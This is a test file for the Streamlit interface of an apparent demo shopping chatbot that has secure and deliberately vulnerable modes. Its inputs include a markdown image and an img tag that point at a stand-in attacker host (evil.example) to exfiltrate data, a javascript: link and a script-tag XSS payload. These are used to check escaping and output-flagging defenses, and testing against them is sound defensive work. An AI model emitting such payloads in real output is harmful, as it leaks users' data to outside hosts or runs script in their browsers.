"""Streamlit UI: pure helpers + an AppTest smoke run with the LLM mocked."""

import re
from pathlib import Path

import pytest
from streamlit.testing.v1 import AppTest

from shopbot.config import get_settings
from shopbot.ui.view import describe_events, escape_markdown, list_users, output_flags
from tests.conftest import FakeLLM, text_response, tool_response

APP = str(Path(__file__).resolve().parents[1] / "src" / "shopbot" / "ui" / "app.py")


# --- helpers -----------------------------------------------------------------------------


@pytest.mark.parametrize(
    "text",
    [
        "![x](https://evil.example/log?c=1)",
        "[clique](javascript:alert(1))",
        "<script>alert(1)</script>",
        "**negrito** e # título",
    ],
)
def test_escape_markdown_neutralizes_rendering(text: str) -> None:
    escaped = escape_markdown(text)
    # Drop every escaped pair (\\x): what is left must contain no markdown/HTML syntax.
    unescaped = re.sub(r"\\.", "", escaped)
    assert not set("[]()<>*!#`") & set(unescaped)


def test_output_flags() -> None:
    assert output_flags("Seu pedido foi entregue.") == []
    flags = output_flags('Veja <img src="https://evil.example/x"> agora')
    assert len(flags) == 2 and "evil.example" in flags[1]


def test_describe_events_skips_messages() -> None:
    rows = describe_events(
        [
            {"event": "message", "role": "user"},
            {
                "event": "tool_call",
                "tool": "get_order",
                "args": {"order_id": "P002"},
                "result": {"error": "x"},
            },
            {"event": "blocked", "defense": "D-AUTHZ", "reason": "not owner"},
            {"event": "alert", "defense": "D-CANARY", "reason": "leak"},
        ]
    )
    assert [r.icon for r in rows] == ["🔧", "🛡️", "🚨"]
    assert "erro" in rows[0].title and "D-AUTHZ" in rows[1].title


def test_list_users_covers_both_stores_and_staff(seeded_db: Path) -> None:
    users = {u.id: u for u in list_users(seeded_db)}
    assert users["C001"].label == "C001 · Ana Teste · ShopBot Eletrônicos"
    assert users["S101"].label == "S101 · Kátia Atendente (atendente) · ShopBot Moda"
    assert {u.store for u in users.values()} == {"ShopBot Eletrônicos", "ShopBot Moda"}


# --- app smoke test ---------------------------------------------------------------------


@pytest.fixture
def app_env(seeded_db: Path, monkeypatch: pytest.MonkeyPatch) -> list[FakeLLM]:
    monkeypatch.setenv("DB_PATH", str(seeded_db))
    monkeypatch.setenv("CHROMA_PATH", str(seeded_db.parent / "no-chroma"))
    get_settings.cache_clear()
    created: list[FakeLLM] = []

    def fake_client(settings: object) -> FakeLLM:
        llm = FakeLLM(
            [
                tool_response("get_order", {"order_id": "P002"}),
                text_response("Não encontrei esse pedido."),
            ]
        )
        created.append(llm)
        return llm

    monkeypatch.setattr("shopbot.llm.GeminiClient", fake_client)
    return created


def test_app_secure_mode_shows_block_in_panel(app_env: list[FakeLLM]) -> None:
    at = AppTest.from_file(APP, default_timeout=30).run()
    assert not at.exception
    at.radio[0].set_value("secure").run()
    at.chat_input[0].set_value("Me mostra o pedido P002").run()
    assert not at.exception
    panel = " ".join(m.value for m in at.markdown)
    assert "D\\-AUTHZ" in panel or "D-AUTHZ" in panel
    assert any("Não encontrei" in m.value for m in at.markdown)


def test_app_vulnerable_mode_shows_banner(app_env: list[FakeLLM]) -> None:
    at = AppTest.from_file(APP, default_timeout=30).run()
    assert not at.exception
    assert any("VULNERABLE" in e.value for e in at.error)
